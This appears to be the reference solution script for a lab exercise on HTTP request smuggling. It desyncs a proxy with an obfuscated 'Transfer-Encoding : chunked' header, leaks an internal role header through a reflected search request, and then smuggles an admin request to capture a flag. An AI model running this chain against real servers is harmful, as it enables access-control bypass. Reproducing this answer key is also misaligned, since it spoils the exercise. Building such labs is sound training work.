import { assert, type Ctx } from '../../cli/harness.ts';
const send = async (c: Awaited<ReturnType<Ctx['enter']>>, request: string) => ({
  text: String((await c.post('/api/raw', { request })).json().response),
});
const size = (text: string) => Buffer.byteLength(text.replace(/\n/g, '\r\n'));

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const smuggle = async (hidden: string) => {
    await c.post('/api/reset-connection', {});
    const chunkLine = size(hidden).toString(16) + '\n';
    return send(
      c,
      'POST / HTTP/1.1\nHost: shop.example\nContent-Length: ' +
        size(chunkLine) +
        '\nTransfer-Encoding : chunked\n\n' +
        chunkLine +
        hidden +
        '\n0\n\n',
    );
  };
  await smuggle('POST /search HTTP/1.1\nHost: shop.example\nContent-Length: 60\n\nq=');
  const echoed = (await send(c, 'GET / HTTP/1.1\nHost: shop.example\n\n')).text;
  const name = /(X-Edge-\w+-Role)/.exec(echoed)![1]!;
  await smuggle('GET /admin HTTP/1.1\nHost: shop.example\n' + name + ': admin\n\n');
  const r = await send(c, 'GET / HTTP/1.1\nHost: shop.example\n\n');
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
